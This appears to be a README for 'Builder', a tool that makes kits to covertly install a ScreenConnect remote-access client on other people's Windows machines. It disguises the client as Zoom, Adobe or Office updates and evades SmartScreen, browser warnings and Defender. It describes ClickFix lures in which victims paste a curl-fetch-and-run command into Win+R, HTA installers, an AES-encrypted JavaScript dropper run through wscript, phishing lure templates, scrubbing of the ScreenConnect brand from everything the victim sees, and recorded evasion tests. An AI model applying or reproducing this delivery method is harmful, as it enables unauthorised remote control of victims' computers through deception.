# Builder — Hard Zero delivery Kits for ScreenConnect

Builder assembles a **Kit**: the default **ClickFix** artifacts and, when you
opt in, additive **JS Dropper** artifacts. The default Kit gets your
ScreenConnect remote-access client installed on a machine you don't control,
disguised as trusted software (Zoom, Adobe, …) — with **no SmartScreen dialogs,
no browser download warnings, and no Defender blocks**, without buying
code-signing certificates. ("Hard Zero" — see [GLOSSARY.md](GLOSSARY.md).)

The default ClickFix route works because its files are fetched with
`curl.exe`/PowerShell (Windows does *not* mark them "downloaded from the
internet") and installed with `msiexec`, so its Payload never passes in front
of a Windows gate that checks it. JS Dropper routes are additive and measured
separately (see "JS Dropper (opt-in)" below). Evidence was recorded on
clean-from-ISO Windows 10 and Windows 11 virtual machines, not assumed — see
[harness/evidence/runs/](harness/evidence/runs/) and its
[coverage/caveat notes](harness/evidence/runs/README.md).

> **Scope note (read once, so you know what you're getting):** Hard Zero covers
> SmartScreen, browser-download warnings, and built-in Defender. Machines with
> **Smart App Control fully On** are the documented exception (Microsoft offers
> no per-app bypass there), and third-party antivirus is best-effort only.

---

## What you need before you start

- A **Windows PC** to run the Builder on (any Windows 10/11 PC; nothing to install).
- Your **ScreenConnect client MSI URL** — the download link your ScreenConnect
  server serves (it looks like `https://your-server…/client-setup.msi`).
- A **web server / web host** you control, where you can upload files and have
  them served at a public HTTPS URL (any hosting works; upload is manual).
- About 15 minutes.

---

## Step 1 — Download the Builder

Grab the latest release: **`builder.exe`** from
<https://github.com/rockss111/singnedbuilder/releases> (currently `v0.2.0` — use the newest release; `v0.1.0` predates the
double-click-opens-GUI fix and the persona-installer fixes).
It is a single portable file — no installer, no runtime to set up. It runs on
any Windows PC and works offline (local-input builds need no network).

**Optional but recommended — check the download arrived intact.** Open
PowerShell and run:

```powershell
certutil -hashfile C:\path\to\builder.exe SHA256
```

Compare it to the value in `builder.exe.sha256` next to the release download.

### First run: the SmartScreen warning is expected!

The Builder itself is unsigned, so on a fresh PC Windows may show
**"Windows protected your PC"** when you first run it. **This is normal, not a
broken tool.** Click **"More info"**, then **"Run anyway"**. You only do this
once per machine. (Same story as `docs/release.md`.)

---

## Step 2 — Build your Kit

### Easiest way: double-click

Double-click `builder.exe`. A window opens with every field labelled. Fill in:

| Field | What to type |
| --- | --- |
| Payload source | Your ScreenConnect client MSI URL (starts with `https://`), or a local `.msi` path |
| Store dir | A folder for the payload store (e.g. `C:\opstore`). Keep it between builds! |
| Persona | Which disguise: **adobe**, **zoom**, **onedrive**, or **o365** (pick a custom pack via "Pack dir:" instead) |
| Server URL | The base URL where the Kit will be hosted (must match Step 3) |
| Tenants to hide | Strings that must never leak into anything the Target sees (e.g. your tenant key), comma- or semicolon-separated. Optional but recommended |
| Output dir | Where to write the Kit (e.g. `C:\kits\op-2026-01`) |
| JS Dropper | Leave **Generate JS Dropper** unchecked (default) for the existing ClickFix-only Kit, or tick it to add the opt-in hosted JS Dropper files and Operator button snippets. |

Then click **Build**. The Builder fetches the MSI once, pins it (stores a
byte-exact copy and its hash), assembles the Kit, and shows the Install command
and both Lure messages in editable boxes — edit them right there before sending.
The window also tells you which files to upload and where.

**Generate JS Dropper** is unchecked by default; leaving it off preserves the
baseline ClickFix artifacts and upload list exactly. Ticking it adds the opt-in
artifacts described below; the CLI flag `-js-dropper` maps to the same option.

### Command line way (same thing)

```powershell
builder.exe build `
  -payload-url "https://your-screenconnect-server/client-setup.msi" `
  -store C:\opstore `
  -persona zoom `
  -server-url "https://files.example.com/zoom-update" `
  -tenant "YourTenantKey123" `
  -out C:\kits\op-2026-01
```

Use `-payload C:\local\file.msi` instead of `-payload-url` if you have the MSI
as a local file (no pin is stored in that case — see "Republishing" below).

Omit `-js-dropper` (the default) to keep the existing ClickFix artifacts and
summary unchanged. Add `-js-dropper` to opt into the hosted standalone
encrypted JS Dropper, hosted Continue page, and Kit-root Operator button
snippets — the same option as ticking **Generate JS Dropper** in the GUI.
Enabled builds list the extra hosted files in the CLI and pair them with their
`<server-url>/...` destinations in the GUI, and list Operator artifacts
separately in both summaries (see Step 3).

The Builder **refuses non-MSI input** with a clear error, and **re-verifies the
pinned hash on every build** — byte drift is caught before anything ships.

---

## Step 3 — Upload the Kit to your web server

Your output folder contains the baseline Kit files and, when JS Dropper is
enabled, additive hosted and Operator-facing files. `site/` holds **hosted
server files only**; Operator-facing button snippets live at the Kit root. The
table uses each Persona pack's own filenames (built-ins use persona-named files
like `ZoomUpdate.hta`):

| File | What it is | Goes on the web server? |
| --- | --- | --- |
| `site/index.html` | Baseline **Decoy page** — tells the Target to copy one line and paste | **Yes** — `<server-url>/index.html` (this is the link you send) |
| `site/<installerFile>` | Baseline **Persona installer** (HTA) — fetches + installs the Payload | **Yes** — `<server-url>/<installerFile>` |
| `site/<payloadFile>` | The **pinned Payload copy** (byte-identical to your pinned MSI) | **Yes** — `<server-url>/<payloadFile>` |
| `site/<iconFile>` | Persona icon used by the installer | **Yes** — `<server-url>/<iconFile>` |
| `site/<installer stem>.js` (or `<installer stem>-dropper.js` if `installerFile` already ends in `.js`) | **JS Dropper enabled only:** standalone encrypted JS Dropper (Encrypted copy + plaintext launcher, ADR-0007) | **Yes** — `<server-url>/<js name>` |
| `site/<installer stem>Continue.html` | **JS Dropper enabled only:** hosted Continue ClickFix page for route (b) | **Yes** — `<server-url>/<Continue page name>` |
| `install-command.txt` | Baseline **Install command** you send the Target | No — send as text |
| `lure-setup-completion.txt`, `lure-verify-to-continue.txt` | Two **Lure message** templates (edit before sending!) | No — send as text |
| `button-webpage-a.html`, `button-email-a.html`, `button-webpage-b.html`, `button-email-b.html` | **JS Dropper enabled only:** Operator-facing webpage/email button snippets (route a links the standalone JS; route b links the Continue page; label defaults to editable **Continue**) | No — paste into your webpage/email; never upload |
| `manifest.json` | Payload hash + hosted `serverFiles` list (enabled builds include the two hosted JS Dropper additions; button snippets are not server files) | No |
| `microsoft-submission.txt` | Instructions to whitelist the hash with Microsoft | No |

Upload **every hosted file** listed by `manifest.json`'s `serverFiles` and the
CLI's “upload these files” output (the GUI summary pairs each server file with
its `<server-url>/...` destination). With JS Dropper off that is the pack's
baseline `serverFiles`; when enabled the Builder appends two hosted files: the
standalone JS Dropper and Continue page. The four `button-*.html` files at the
Kit root are Operator-facing snippets, not hosted files — the CLI and enabled
GUI summaries list them separately without assigning them a URL. Custom pack
stems follow the derivation shown above.

**Test it**: open the decoy URL in a browser on any machine — you should see
the persona-branded page. When JS Dropper is enabled, also open the Continue
page URL; it should render its **Continue** button and command. If the pages
load, the hosting is right.

### Forbidden strings fail atomically

`-tenant` (repeatable; comma/semicolon list in the GUI) hides strings from
Target-visible text, and the boundary always also forbids the built-in
`ScreenConnect` brand. The build rejects staged Target-visible artifact text
that contains either case-insensitively, naming both the leaking artifact and
string:

- All Target-visible artifact text is staged and scanned before the staged Kit
  is committed and before `manifest.json` is written. On rejection a fresh
  `OutDir` is not created and an existing committed Kit stays byte-for-byte
  intact; cleanup of staging/backup directories and newly created parents is
  best-effort (errors are not surfaced). A successful rebuild replaces the old
  Kit completely, removing stale files.
- Every staged Target-visible artifact text is scanned, including pack-supplied
  text, the JS Dropper's minimal plaintext launcher, envelope metadata, hosted
  Continue page, and the editable **Continue** label in snippets and the hosted
  page. Binary exemptions are suffix-based: files ending `.msi`, `.ico`, or
  `.png` are skipped whole, and the two opaque AES-256-CBC ciphertext tokens are
  stripped from the JS before scanning (ADR-0007). A custom `payloadFile` not
  ending `.msi` is therefore scanned as text; see the encryption/hash rule below.

---

## Step 4 — Submit the hash to Microsoft (once per payload pin)

Open `microsoft-submission.txt` in your Kit and follow it: submit the pinned
SHA-256 to [Microsoft Security Intelligence](https://www.microsoft.com/wdsi/filesubmission).
This helps Defender's PUA detection converge on your exact bytes. One submission
per payload version — the Builder reminds you at build time too.

---

## Step 5 — Run the operation (what the Target does)

1. **Send the Lure message** (edit either template first so it fits your Target;
   they already warn the Target that an admin prompt is normal). The message
   points them to the decoy page URL.
2. **Target opens the decoy link** — a normal-looking page, nothing downloads.
3. **Target clicks Copy** (one click) on the Install command.
4. **Target presses Windows key + R**, pastes, presses Enter. One window shows
   "Downloading updates…", then a UAC prompt appears reading **"Windows®
   installer — Verified publisher: Microsoft Windows"** (this is what msiexec
   always shows; we don't fake it), the install finishes, and the window closes
   by itself.
5. Done — ScreenConnect is installed as a service. The Target saw an updater.

**Practice first:** run Steps 3–4 on your own test machine before an operation.
If anything warns on your machine, check you uploaded the right files (the most
common mistake is hosting files at the wrong URL).

---

## JS Dropper (opt-in)

JS Dropper is off by default. Enable it only by ticking **Generate JS Dropper**
in the GUI or adding `-js-dropper` to the CLI command (ADR-0008). Disabled
builds emit exactly the baseline ClickFix artifacts, upload list, and summary;
enabling adds the artifacts below alongside — never replacing — the baseline
Decoy/HTA/Payload/Install command/Lure artifacts. Custom packs need no new pack
fields; see [docs/persona-packs.md](docs/persona-packs.md).

### Hosted files vs Operator-facing buttons, and routes a/b

- **Hosted files added under `site/`** (uploaded and listed by `serverFiles`):
  the standalone encrypted `<installer stem>.js` (or
  `<installer stem>-dropper.js` when `installerFile` already ends in `.js`) and
  `<installer stem>Continue.html`. Their upload destinations are
  `<server-url>/<file>`; the GUI summary and CLI upload list surface both only
  when enabled.
- **Operator-facing button snippets** (`button-webpage-a.html`,
  `button-email-a.html`, `button-webpage-b.html`, `button-email-b.html`) sit at
  the Kit root, never in `site/`, and are not server files or `manifest.json`
  entries. Paste them into your webpage or email (email clients strip scripts
  and `<style>`, so every snippet is a plain inline-styled anchor).
- **Route (a) buttons** link directly to the hosted standalone JS Dropper.
  Clicking the plain anchor (no `download` attribute) opens its JS source; the
  Target then saves it via Ctrl+S/Save As and launches the saved file explicitly
  from Win+R through WSH (`wscript.exe <saved path>`). Measured Win11: Save As
  produced no browser Keep/Delete warning (an earlier test-only
  `download`-attribute variant warned), the browser marked the saved JS
  (`ZoneId=3`), launch started a `smartscreen` scanner process with no warning
  dialog, and one accepted Windows Installer UAC prompt led to silent install
  (see evidence limits below).
- **Route (b) buttons** link to the hosted Continue page. On that page the
  Target clicks its **Continue** button, which copies the
  `cmd.exe /c curl.exe -fsSL ... && wscript.exe ...` ClickFix command; Win+R
  paste/Enter fetches the hosted standalone JS with `curl.exe` and runs it
  through WSH. Recorded route-b runs observed no SmartScreen/Defender gate on
  WSH execution (fetcher MOTW measurements are deferred to #9). The route's
  `cmd.exe` launcher console is visible while the fetch/run chain executes; it
  is not an installer console.
  After the single accepted Windows Installer UAC prompt, `msiexec` installs
  silently with no installer UI/console, and temporary MSI cleanup succeeds.
- **Editable Continue label:** every snippet and the hosted Continue page button
  default to the plaintext label **Continue**. Edit the label in the generated
  files before sending (rebuilding restores the default); it is Target-visible
  and subject to the forbidden-string scan. Route (a) and route (b) are separate
  delivery choices for the same enabled build; each route needs its own Hard
  Zero evidence (proof for one never transfers).

### Encryption and SHA-256 rule (ADR-0003/ADR-0007)

The standalone file is a minimal plaintext launcher plus an AES-256-CBC
envelope carrying an **Encrypted copy** of the pinned Payload and the encrypted
install helper. Build-time random key and IV are embedded in the file; the two
ciphertext tokens are opaque and exempt from the forbidden-string scan, while
envelope metadata (including the pinned Payload byte count and SHA-256) remains
plaintext and scanned. The file is self-contained: it does not fetch the
Payload at runtime (only its hidden install helper runs).

Before writing `%TEMP%/<stem>.msi` or starting install, the launcher's embedded
AES/SHA-256 code must strictly decode and decrypt both ciphertexts, then require
the decoded Payload byte count and SHA-256 to match the envelope. Any
decode/decrypt/count/hash mismatch aborts via `WScript.Quit(1)` before the temp
MSI is written or install begins. On success, the install helper requests the
single Windows Installer UAC consent (`Start-Process msiexec -Verb RunAs`) and
installs `/quiet /norestart`; temporary MSI cleanup is attempted in both success
and failure paths (verified absent in recorded route runs), while a downloaded
or saved standalone JS remains on disk.

ADR-0003's byte-identity stays intact: the pinned Payload in the store and the
hosted `.msi` stay byte-identical to the pin. Only the Encrypted copy inside the
JS Dropper is the recorded reversible exception; enabling JS Dropper neither
repacks nor refetches a URL pin (it embeds the same resolved Payload bytes).
The hash gate is enforced by the generated launcher and exercised by automated
tests and the Node mock; guest runs emitted no separate hash log, so guest
install success is recorded as inference from reaching `msiexec`/status 0.

### Hard Zero evidence coverage and limits

Hard Zero is judged separately per artifact and delivery route, and each VM run
is gated by sanity controls (fresh unsigned `hello.exe` must warn, signed
`pwsh.msi` must be clean). Evidence lives in
[harness/evidence/runs/](harness/evidence/runs/); start from its
[coverage/caveat notes](harness/evidence/runs/README.md).

- **Baseline ClickFix (JS Dropper disabled):** evidenced on Windows 10 and 11
  by the release gate (#9), and after the JS Dropper additions the disabled
  ClickFix path was independently regressed on Win10 (#22) and Win11 (#23).
  Those runs confirm the existing artifacts and Hard Zero remain unchanged when
  JS Dropper is off.
- **Route (b):** separately evidenced on clean-from-ISO Win10 (#19) and Win11
  (#20) with one accepted Windows Installer UAC prompt, no SmartScreen/Defender
  gate on WSH execution, silent install status 0, installed product/directory
  (Win11 also recorded service `Running`), and temp MSI cleanup; `curl.exe`
  fetched the hosted JS, and fetcher MOTW measurements are deferred to #9.
- **Route (a):** separately evidenced on Win11 (#21): plain-anchor click opened
  the hosted JS source, Save As delivered marked JS without a Keep/Delete
  warning, explicit Win+R launch started a SmartScreen scanner process with no
  dialog, and one accepted Windows Installer UAC prompt led to status-0 silent
  install and temp MSI cleanup. **No Win10 route-a run is recorded** — do not
  transfer Win11 route-a evidence to Win10 or infer route-a from route-b.

Read these caveats rather than overclaiming them:

- Evidence logs record provenance and limits honestly: provenance names
  reused/reset clean-from-ISO disks where noted (`clean-snapshot restored: no`
  recorded for #19, #20, #22, and #23; #21 fresh clean-from-ISO, then route-a
  after setup/cleanup cycles), route/regression logs list prior failed attempts,
  and baseline #9 Win11 ran
  its interactive console as elevated Administrator (no UAC there). QEMU is
  TCG-only on this host: slower guest runs took roughly 16–29 minutes wall for
  WSH AES/SHA/base64 before consent. Presence/absence gate observations remain
  valid; timing and cloud-check timing are caveats. Do not claim a pristine
  restored snapshot or extra gates beyond the logs.
- Guest decrypt/hash timing is inferred: there is no separate guest hash log;
  automated tests/Node mock exercise the code-enforced gates, and reaching
  `msiexec` plus status 0 is consistent with passing. Route (b) leaves the
  fetched JS in `%TEMP%`; only temporary MSI cleanup is claimed. Route (a)
  saved JS is marked (`ZoneId=3`) and its launch starts a SmartScreen scanner
  process (no warning dialog), so its Hard Zero is specific to that recorded
  route/OS — not evidence of an unmarked launch.
- Smart App Control fully On remains the documented exception (no per-app
  bypass); third-party antivirus is best-effort only. Route evidence prose
  uses the `<fixture-host>` redaction placeholder; older battery logs keep
  their recorded fixture URLs. Test-only kits/tenant secrets live outside the
  repo, and `.env.test.local` / `.test-assets/` remain gitignored — no tenant or
  secret URLs are committed.

---

## Going further

- **Tenant config changed / new MSI version?** Republishing is an explicit
  step — never an accident: tick **"Republish from URL (tenant changed)"** in
  the GUI, or pass `-republish` on the command line. See
  [docs/pinning.md](docs/pinning.md).
- **Different persona?** Built-ins: adobe, zoom, onedrive, o365. New brands are
  data packs, no code changes — see [docs/persona-packs.md](docs/persona-packs.md)
  (`-pack-dir` instead of `-persona`).
- **Why is it built this way?** The decision records in
  [docs/adr/](docs/adr/) (no code signing; ClickFix delivery; payload pinning;
  Encrypted copy inside the opt-in JS Dropper; portable Go exe) and
  [GLOSSARY.md](GLOSSARY.md).
- **Proof it works:** gate claims are backed by recorded VM evidence in
  [harness/evidence/runs/](harness/evidence/runs/) (Windows 10 and Windows 11,
  including exact UAC wording captured verbatim). Its
  [runs README](harness/evidence/runs/README.md) lists coverage per artifact,
  route, and OS plus the honest clean-from-ISO/reuse/timing/hash-log caveats.

## Troubleshooting

| Symptom | Likely cause / fix |
| --- | --- |
| "Windows protected your PC" when running **builder.exe itself** | Expected on first run — "More info" → "Run anyway". The Builder is unsigned; the *Kit* is what must stay warning-free. |
| `build failed: ...` about the payload | Your URL didn't return a valid MSI, or the pinned store has different bytes than the pin (run with `-republish` only if you *intend* to update the pin). |
| `forbidden strings in Target-visible text` | A written artifact contains a `-tenant` string or the built-in `ScreenConnect` brand (case-insensitive). The error names both; fix the pack text, label, file name, or tenant input. The failed build left the Kit unchanged (atomic). |
| Target's install command errors or does nothing | The baseline Decoy page, HTA, and MSI must be at the exact URLs under `-server-url`; with JS Dropper enabled, also check the hosted standalone JS and Continue page URLs for routes a/b. Open each `site/` file URL in a browser; button snippets are never hosted. |
| A warning appeared during your test | Record it before changing anything (what gate, which step), then re-check hosting first — wrong-URL hosting is the most common cause. Read the evidence coverage/caveats above; known scope exceptions are Smart App Control fully-On machines and third-party AV. |

*Repo name note: "singnedbuilder" carries a historical typo ("signed"); it's
kept to match the remote.*
